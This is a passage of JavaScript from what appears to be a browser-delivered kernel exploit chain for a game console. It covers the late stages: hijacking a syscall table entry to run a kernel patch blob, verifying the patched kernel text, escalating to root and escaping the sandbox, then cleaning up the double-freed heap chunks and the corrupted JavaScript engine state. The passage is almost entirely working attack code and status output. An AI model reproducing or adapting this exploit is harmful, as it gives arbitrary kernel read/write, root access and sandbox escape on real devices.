mark("KPATCH-COPY", kpatch.length
+ " bytes written to " + mapped
+ ", first qword reads " + headBack);
check("blob-rwx-memory-byte"
+ "byte", copied, "");
if (copied && params.get("patch") === "0") {
mark("KEXEC-WITHHELD", "?patch=0 -- "
+ "sysent was NOT modified and the "
+ "blob was NOT executed. Everything "
+ "up to that point is proven above.");
} else if (copied) {
kview(sysent).setUint32(0, 2, true);
kview(sysent).setBInt(8, gadget, true);
kview(sysent).setUint32(0x2c, 1, true);
const armed = sameI64(
kview(sysent).getBInt(8, true), gadget);
mark("SYSENT-ARMED", "sy_call -> " + gadget
+ (armed ? "  confirmed" : "  MISMATCH"));
let kexecRet = -2;
if (armed) kexecRet = scAny(SYS_KEXEC,
mapped).i32;
kview(sysent).setUint32(0, syNarg, true);
kview(sysent).setBInt(8, syCall, true);
kview(sysent).setUint32(0x2c, syThrcnt, true);
const restored =
sameI64(kview(sysent).getBInt(8, true),
syCall)
&& kview(sysent).getUint32(0, true)
=== syNarg
&& kview(sysent).getUint32(0x2c, true)
=== syThrcnt;
mark("KEXEC", "syscall(661, " + mapped
+ ") = " + kexecRet
+ "   sysent restored=" + restored);
check("sysent661-put"
+ "as it was", restored,
restored ? "" : "sy_call is still the "
+ "gadget -- do not call 661");
check("blob-ran-ring-0"
+ "returned 0", kexecRet === 0,
"kexec returned " + kexecRet);
const after2 = [], stillCond = [];
for (let i = 0;
i < KPATCH_JMP_SITES.length; ++i) {
const off2 = KPATCH_JMP_SITES[i];
site.u8.fill(0);
kv.kread(site.addr, kbase.add32(off2), 1);
const b = site.u8[0];
after2.push("0x" + off2.toString(16)
+ ":" + hexByte(b));
if (b !== 0xeb) stillCond.push(
"0x" + off2.toString(16));
}
mark("KPATCH-VERIFY", after2.join(" "));
const patchedOk = stillCond.length === 0;
check("gated-site-reads-0xeb"
+ "read back out of live kernel "
+ "memory", patchedOk,
patchedOk ? "the kernel's own text "
+ "changed under us -- that is "
+ "the patch, and nothing in "
+ "userland could have done it"
: "still conditional: "
+ stillCond.join(" "));
kpatched = kexecRet === 0 && patchedOk
&& restored;
if (kpatched) {
mark("KERNEL-PATCHED",
(kpatchName || "the blob")
+ " applied and verified "
+ "(main.js:106-116).");
if (PATCH_SETTLE > 0) {
mark("PATCH-SETTLE",
"ms=" + PATCH_SETTLE);
settle(PATCH_SETTLE);
}
}
}
}
}
} catch (e) {
mark("KPATCH-THREW", (e && e.message)
? e.message : String(e));
}
}
}
}
} catch (e) {
mark("KERNELVIEW-THREW", (e && e.message)
? e.message : String(e));
mark("KERNELVIEW-ABORTED", "the pipe primitive did "
+ "not come up. Nothing below depends on it and "
+ "the kernel R/W proofs above still stand.");
}
} else {
mark("FASTRW-SKIPPED", "no pipe struct addresses -- curproc "
+ "was unavailable, so the ofiles walk never ran and "
+ "there is nothing to aim the pipebuf at");
}
mark("STAGE-5-DONE", "karw=pktopts-fd" + pktoptsTwins[0]
+ " kv=" + (kv ? "up" : "down"));
return true;
})();
check("stage 2 completed", leakOk, "");
} else if (committed) {
mark("DANGLING", "the chunk was freed twice and NOT reclaimed. "
+ "kernel data may alias it. reboot the console now.");
rebootRequired = true;
}
mark("PROOF-SUMMARY", "pass=" + passCount + " fail=" + failCount);
if (twins) {
mark("VERDICT", payloadRunning
? "karw=1 root=1 sandbox=escaped kpatch=1 payload=1 reboot=0"
: kpatched
? "karw=1 root=1 sandbox=escaped kpatch=1 payload=0"
: jailbroken
? "karw=1 root=1 sandbox=escaped kpatch=0"
: repaired
? "karw=1 repair=1 root=0"
: kv
? "karw=1 repair=0 root=0"
: "doublefree=1 reclaim=1 karw=pktopts kv=0");
state(repaired ? "REPAIRED -- tearing down..."
: kv ? "KERNELVIEW LIVE -- REBOOT"
: "DOUBLE FREE ACHIEVED -- REBOOT", "warn");
if (jailbroken) mark("JAILBROKEN", "uid=0 cr_sceAuthId=SYSCORE "
+ "cr_sceCaps=-1 fd_rdir=rootvnode fd_jdir=rootvnode");
} else if (committed) {
state("FREED BUT NOT RECLAIMED -- REBOOT NOW", "bad");
} else if (failCount === 0) {
state("no win in " + attemptsUsed + " attempts", "warn");
} else {
state("see log", "bad");
}
} catch (e) {
mark("STEP4D-FAILED", (e && e.message) ? e.message : String(e));
mark("PROOF-SUMMARY", "pass=" + passCount + " fail=" + failCount);
state("FAILED -- see log", "bad");
} finally {
const teardown = !committed || repaired;
try {
if (!teardown) {
mark("CLEANUP-SKIPPED", "the 0x80 chunk was freed twice and the "
+ "repair did not verify. every further syscall is another "
+ "chance for the kernel to touch it, so nothing is torn "
+ "down beyond the scheduler and the userland corruptions.");
} else if (sc && mFunctionPatched) {
let n = 0;
for (let i = 0; i < openFds.length; ++i)
if (openFds[i] > 0 && sc(SYS.close, openFds[i]).i32 === 0) n++;
mark("FDS-CLOSED", n + "/" + openFds.length + " block/loopback fds"
+ (pipeFdsHeld ? "   pipes " + pipeFdsHeld
+ " deliberately left open, +1 reference each" : ""));
}
} catch (e) {
mark("FD-CLEANUP-FAILED", (e && e.message) ? e.message : String(e));
}
try {
if (sc && mFunctionPatched && liveAioIds.length && teardown) {
const idBuf = new ArrayBuffer(AIO_MAX_NUM * 4);
const idDv = new DataView(idBuf);
const idAddr = (function () {
const cell = p.leakval(idBuf);
const impl = p.read8(cell.add32(0x10));
return p.read8(impl.add32(0x10));
})();
const outBuf = new ArrayBuffer(AIO_MAX_NUM * 4);
const outAddr = (function () {
const cell = p.leakval(outBuf);
const impl = p.read8(cell.add32(0x10));
return p.read8(impl.add32(0x10));
})();
keepAlive.push(idBuf, idDv, outBuf);
let done = 0;
for (let i = 0; i < liveAioIds.length; i += AIO_MAX_NUM) {
const step = Math.min(AIO_MAX_NUM, liveAioIds.length - i);
for (let j = 0; j < step; ++j)
idDv.setUint32(j * 4, liveAioIds[i + j], true);
sc(SYS.aio_multi_poll, idAddr, step, outAddr);
sc(SYS.aio_multi_delete, idAddr, step, outAddr);
done += step;
}
mark("AIO-CLEANED", done + " sprayed ids deleted exactly once");
}
} catch (e) {
mark("AIO-CLEANUP-FAILED", (e && e.message) ? e.message : String(e));
}
try {
if (teardown && sc && mFunctionPatched) {
let n = 0;
for (let i = 0; i < ipv6Socks.length; ++i)
if (ipv6Socks[i] > 0 && sc(SYS.close, ipv6Socks[i]).i32 === 0) n++;
mark("IPV6-SOCKS-CLOSED", n + "/" + ipv6Socks.length
+ " reclaim sockets; each still owned its own rthdr");
}
} catch (e) {
mark("IPV6-CLOSE-FAILED", (e && e.message) ? e.message : String(e));
}
try {
if (teardown && sc && mFunctionPatched && pktoptsTwins.length) {
const r = [];
for (let i = 0; i < pktoptsTwins.length; ++i)
if (pktoptsTwins[i] > 0)
r.push(pktoptsTwins[i] + ":"
+ sc(SYS.close, pktoptsTwins[i]).i32);
mark("PKTOPTS-TWINS-CLOSED", r.join("  ")
+ "   (fd " + pktoptsTwins[0] + " is the single free of the "
+ "0x100 chunk at " + (repaired ? "the audited address" : "?")
+ ")");
}
} catch (e) {
mark("PKTOPTS-CLOSE-FAILED", (e && e.message) ? e.message : String(e));
}
try {
if (teardown && sc && mFunctionPatched && twinSocks.length) {
const r = [];
for (let i = 0; i < twinSocks.length; ++i)
if (twinSocks[i] > 0)
r.push(twinSocks[i] + ":" + sc(SYS.close, twinSocks[i]).i32);
mark("RTHDR-TWINS-CLOSED", r.join("  ")
+ "   (rthdr nulled, so the 0x80 chunk is freed by nobody "
+ "and leaks)");
}
} catch (e) {
mark("RTHDR-CLOSE-FAILED", (e && e.message) ? e.message : String(e));
}
try {
if (teardown && kvProbe) {
const r = kvProbe();
mark("POST-CLEANUP-READ", "kv reads " + (r.word || "null")
+ " as '" + r.str + "' after every socket is closed");
check("kernel-r-w-primitive-survives",
r.str === "evf cv", "got '" + r.str + "'");
cleanupDone = r.str === "evf cv";
let soak = 0;
for (let i = 0; i < 10; ++i) {
await new Promise(function (res) { setTimeout(res, 200); });
if (sc(SYS.getpid).i32 > 0 && kvProbe().str === "evf cv") soak++;
}
mark("SOAK", soak + "/10 checks over 2 s: getpid and an 8-byte "
+ "kernel read both still work");
check("console-standing-2-s-after",
soak === 10, soak + "/10");
} else if (teardown) {
cleanupDone = true;
mark("POST-CLEANUP", "no kv probe was installed, so cleanup is "
+ "unproven beyond the close() return values");
}
} catch (e) {
mark("POST-CLEANUP-FAILED", (e && e.message) ? e.message : String(e));
}
try {
if (sc && mFunctionPatched && savedMask && savedPrio && restoreCtx) {
const mb = restoreCtx.maskBuf, pb = restoreCtx.prioBuf;
const ID = new int64(0xffffffff, 0xffffffff);
mb.u8.fill(0);
mb.dv.setUint32(0, savedMask.low, true);
mb.dv.setUint32(4, savedMask.hi, true);
const ar = sc(SYS.cpuset_setaffinity, CPU_LEVEL_WHICH,
CPU_WHICH_TID, ID, 0x10, mb.addr).i32;
pb.dv.setUint16(0, savedPrio[0], true);
pb.dv.setUint16(2, savedPrio[1], true);
const pr = sc(SYS.rtprio_thread, RTP_SET, 0, pb.addr).i32;
mb.u8.fill(0);
sc(SYS.cpuset_getaffinity, CPU_LEVEL_WHICH, CPU_WHICH_TID,
ID, 0x10, mb.addr);
const backMask = new int64(mb.dv.getUint32(0, true),
mb.dv.getUint32(4, true));
pb.dv.setUint16(0, 0xffff, true);
pb.dv.setUint16(2, 0xffff, true);
sc(SYS.rtprio_thread, RTP_LOOKUP, 0, pb.addr);
const backPrio = [pb.dv.getUint16(0, true), pb.dv.getUint16(2, true)];
const good = sameI64(backMask, savedMask)
&& backPrio[0] === savedPrio[0] && backPrio[1] === savedPrio[1];
mark("THREAD-ATTRS-RESTORED",
"affinity set=" + ar + " reads " + backMask
+ "   rtprio set=" + pr + " reads {" + backPrio + "}"
+ "   wanted " + savedMask + " {" + savedPrio + "}"
+ (good ? "  ok" : "  MISMATCH -- the next page load will "
+ "run on a mis-scheduled main thread"));
}
} catch (e) {
mark("THREAD-ATTRS-RESTORE-FAILED", (e && e.message) ? e.message : String(e));
}
try {
if (workerArmed && rpc) {
const d = await rpc("disarm");
mark("WORKER-DISARMED", "restored=" + d.restored
+ " expm1(1)=" + d.expm1);
workerArmed = false;
}
} catch (e) {
mark("WORKER-DISARM-FAILED", (e && e.message) ? e.message : String(e));
}
try {
if (workerWired && window.p && wMasterAddr && origWorkerVector) {
window.p.write8(wMasterAddr.add32(0x10), origWorkerVector);
workerWired = false;
mark("WORKER-UNWIRED", "master.m_vector restored");
}
} catch (e) {
mark("WORKER-UNWIRE-FAILED", (e && e.message) ? e.message : String(e));
}
try {
if (cellCorrupted && window.p && mainPivotAddr && mainSavedCell) {
window.p.write8(mainPivotAddr, mainSavedCell);
cellCorrupted = false;
mark("JSCELL-RESTORED", "late -- the window was left open");
}
} catch (e) { }
try {
if (mFunctionPatched && window.p && execAddr && origNative) {
const a = execAddr.add32(0x28);
window.p.write8(a, origNative);
mFunctionPatched = false;
const back = window.p.read8(a);
const v = Math.expm1(1);
mark("EXPM1-RESTORED", "m_function=" + back
+ (sameI64(back, origNative) ? " ok" : " MISMATCH")
+ "  expm1(1)=" + v
+ (Math.abs(v - 1.718281828459045) < 1e-12 ? " ok" : " WRONG"));
}
} catch (e) {
mark("EXPM1-RESTORE-FAILED", (e && e.message) ? e.message : String(e));
}
mark("PROOF-SUMMARY-FINAL", "pass=" + passCount + " fail=" + failCount
+ " (incl. teardown)");
const stillDirty = (rebootRequired || committed || committed2)
&& !(repaired && cleanupDone);
if (stillDirty) {
mark("REBOOT-REQUIRED", (committed2 ? "TWO aliased pairs are live (0x80 rthdr " + "and 0x100 pktopts). " : "") + "do not keep browsing and do not close the "
+ "browser normally. power the console off and back on.");
try {
stateEl.textContent = "REBOOT THE CONSOLE";
stateEl.className = "bad";
} catch (e) { }
} else if (repaired && cleanupDone) {
mark("SAFE-TO-EXIT", "chunkX=freed-once-by-fd" + pktoptsTwins[0]
+ " chunkY=leaked-0x80 pipes=+1ref-each"
+ " leaks=2-pipe-pairs+0x80");
mark("STEP-4Q-DONE", payloadRunning
? "chain=complete leftovers=none"
: kpatched
? "repaired, torn down, root, kernel patched -- but the payload "
+ "did not start. It is mapped and verified; only the launch "
+ "is missing."
: "the corrupted context is repaired and the environment is "
+ "torn down" + (jailbroken ? ", and the process is root"
: "") + ". See the stage 8/9/10 marks for what is left.");
try {
stateEl.textContent = payloadRunning
? "ALL DONE"
: kpatched ? "ROOT + KERNEL PATCHED -- NO REBOOT"
: jailbroken ? "ROOT -- NO REBOOT NEEDED"
: "REPAIRED -- NO REBOOT NEEDED";
stateEl.className = "ok";
} catch (e) { }
}
if (!uiFinished) {
if (typeof window.__cleanBar === "function") {
try { window.__cleanBar(); } catch (e) { }
}
finishStage1404(false, (stateEl && stateEl.textContent) || "exited before stages");
}
}
})();
